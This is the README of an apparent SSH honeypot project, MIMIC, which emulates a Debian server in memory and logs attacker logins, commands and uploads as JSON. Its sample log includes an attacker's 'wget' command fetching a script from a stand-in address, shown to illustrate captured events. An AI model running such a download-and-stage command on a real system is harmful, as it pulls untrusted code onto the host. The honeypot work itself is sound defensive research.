# MIMIC — SSH Honeypot

[![CI](https://github.com/Kevin1S1/mimic-ssh-honeypot/actions/workflows/ci.yml/badge.svg)](https://github.com/Kevin1S1/mimic-ssh-honeypot/actions/workflows/ci.yml)
[![License: MIT OR Apache-2.0](https://img.shields.io/badge/license-MIT%20OR%20Apache--2.0-blue)](#license)
[![Rust](https://img.shields.io/badge/rust-1.89%2B-orange)](https://www.rust-lang.org/)
[![unsafe: forbidden](https://img.shields.io/badge/unsafe-forbidden-success)](docs/architecture.md#security-invariant)
[![Security Policy](https://img.shields.io/badge/security-policy-blue)](SECURITY.md)

A medium-interaction SSH honeypot written in Rust. It looks like a Debian 12
server: attackers can log in, use a shell with about 100 commands, browse a
filesystem and upload files. Medium-interaction means that the shell answers, but
every answer is emulated in memory. No real shell and no second system is behind
it.

Login attempts, commands, `wget`/`curl` targets and SCP/SFTP uploads are written
as one JSON line per event.

https://github.com/user-attachments/assets/d03d3be6-f769-4540-91d0-ec59b2556179

<sub>Recorded in August 2026. Some details, such as the order of the first log
events, have changed since.</sub>

## Quick start

With Docker. This uses host port 22, and the first start builds the image from
source, which takes a few minutes:

```bash
git clone https://github.com/Kevin1S1/mimic-ssh-honeypot.git
cd mimic-ssh-honeypot
docker compose up -d
ssh root@localhost             # the second password you type is accepted
docker compose logs -f mimic   # the events, as JSON
```

Type any two passwords. The [shipped config](deploy/mimic.toml) rejects the first
password from an address and accepts the second. After that, only the accepted
password works for that account from your address, until the next restart.

Without Docker you need Rust 1.89 or newer and a C compiler. This listens on port
2222 on all interfaces, accepts every password, and stores host keys and uploads
in the current directory:

```bash
cargo run --release
ssh -p 2222 root@localhost     # in a second terminal
```

Excerpt from the log of a session with the shipped login settings (address
replaced, some events and fields left out):

```json
{"timestamp":"2026-12-26T20:36:40.176106Z","level":"INFO","fields":{"event":"auth_attempt","src_ip":"203.0.113.7","username":"root","password":"123456","accepted":false}}
{"timestamp":"2026-12-26T20:36:42.319744Z","level":"WARN","fields":{"event":"auth_attempt","src_ip":"203.0.113.7","username":"root","password":"toor","accepted":true}}
{"timestamp":"2026-12-26T20:36:43.002415Z","level":"INFO","fields":{"event":"command","src_ip":"203.0.113.7","command":"cd /tmp && wget http://198.51.100.7/x.sh","source":"interactive","status":0}}
{"timestamp":"2026-12-26T20:36:43.002456Z","level":"INFO","fields":{"event":"download","src_ip":"203.0.113.7","tool":"wget","url":"http://198.51.100.7/x.sh","dest":"/tmp/x.sh"}}
```

> [!WARNING]
> Before you expose this to the internet, read the [disclaimer](#disclaimer) and
> run it on an isolated host. The Compose stack also starts a daily-reset
> container that has access to the Docker socket, which equals root on the host;
> [Deployment](docs/deployment.md#daily-reset) explains why and how to avoid it.
> If a real SSH server already uses port 22, move it to another port first, or
> you lose remote access to the machine.

## What is interesting about it

- **Attacker input never reaches the operating system through the emulation.**
  The shell, the filesystem and the commands use no process, file or socket API.
  A [test](tests/escape_vectors.rs) scans their source for such APIs and fails CI
  if one appears. `wget` and `nc` record the target and open no connection.
- **No `unsafe` in this crate.** `#![forbid(unsafe_code)]` makes the compiler
  reject it. Dependencies are not covered by that.
- **Limits against abuse.** Connections, session length, run time per line,
  output, virtual files, uploads and log volume all have a limit.
  [One table](SECURITY.md#every-attacker-driven-bound-in-one-place) lists each
  value and the file that enforces it.
- **Close to Debian's OpenSSH 9.2.** Version string, algorithm order, host key
  types, login behaviour and error messages follow the original. Hardware and
  uptime differ from sensor to sensor.
- **Uploads are captured, even interrupted ones.** They are stored under their
  SHA-256 hash, and the log is ready for `jq`, Splunk and Elastic. The
  daily reset deletes stored uploads but keeps the log files, so copy uploads
  elsewhere if you need them longer.

It can still be recognised. For example, the shell has no `for` or `if`, and the
key exchange lacks a few algorithms that OpenSSH offers.
[Where the emulation stops](docs/emulation.md#where-the-emulation-deliberately-stops)
lists the main gaps.

## How it works

```mermaid
flowchart LR
    attacker([Attacker]) <-->|SSH| network

    network["<b>SSH layer</b><br/>src/network"]
    network -->|events| log[("JSON log")]
    network -->|uploads| uploads[("Quarantine")]
    network <-->|input, output| shell

    subgraph memory ["Emulated in memory, no access to the real system"]
        shell["<b>Shell</b><br/>src/shell"] <--> commands["<b>Commands</b><br/>src/commands"]
        commands <--> vfs["<b>Filesystem</b><br/>src/vfs"]
    end
```

What an attacker types goes from the SSH layer into an emulated shell. The shell
calls an emulated command, which reads and changes a filesystem that exists only
in memory. The output goes back to the attacker.

Every connection starts with a fresh copy of the filesystem. Of a session, only
the log and the captured uploads remain on the host.
[Architecture](docs/architecture.md) describes the layers in detail.

## Documentation

| Document | Contents |
|---|---|
| [Architecture](docs/architecture.md) | Layers, module boundary, connection limits, project structure |
| [Emulated Environment](docs/emulation.md) | Filesystem snapshot, full command list, session behaviour, where the emulation deliberately stops |
| [Configuration](docs/configuration.md) | Full `mimic.toml` reference and authentication modes |
| [Logging & SIEM](docs/logging.md) | Event catalogue, `jq` triage recipes, Splunk and Elastic/ECS ingestion |
| [Deployment](docs/deployment.md) | Docker, source builds, systemd, daily reset |
| [SECURITY.md](SECURITY.md) | Threat model, attack-surface matrix, vulnerability reporting |
| [CONTRIBUTING.md](CONTRIBUTING.md) | Module-boundary rule, local checks |
| [CHANGELOG.md](CHANGELOG.md) | Release history |

## Contributing

Pull requests are welcome. Before submitting, run the same checks CI does:

```bash
cargo fmt --all -- --check
cargo test --workspace --all-targets
cargo clippy --workspace --all-targets --all-features -- -D warnings
```

[CONTRIBUTING.md](CONTRIBUTING.md) explains the one rule that is specific to this
repo: the emulated shell, filesystem and commands never touch the real system,
and a test checks that.

## Disclaimer

> This software is provided **"as is"**, without warranty of any kind, express or
> implied. The authors and contributors are not responsible for any damage, data
> loss, security incidents, or legal consequences resulting from the use, misuse,
> or inability to use this software.

MIMIC is a security research tool. Deploying it carries legal and operational
responsibilities that rest entirely with the operator:

1. **Legal compliance** — ensure your deployment complies with all applicable
   local, national, and international laws, including data protection
   legislation (e.g. GDPR), wiretapping/monitoring statutes, and computer crime
   laws.
2. **Data handling** — honeypots collect third-party data (IP addresses,
   credentials, uploaded files). You are responsible for lawful handling,
   appropriate retention policies, and any breach notification obligations.
3. **Network isolation** — deploy in a dedicated, isolated environment.
   Misconfiguration can expose adjacent infrastructure. The authors assume no
   liability if the honeypot is used as a pivot point.
4. **Prohibited uses** — this tool must not be used for unauthorised
   surveillance, entrapment, or any form of offensive cyber operations.
5. **No security guarantees** — MIMIC is designed with defence-in-depth
   principles, but no software is immune to unknown vulnerabilities. Layer
   additional controls (firewalls, VLANs, monitoring) around any production
   deployment.

## License

Licensed under either of [MIT](LICENSE-MIT) or [Apache-2.0](LICENSE-APACHE) at
your option.
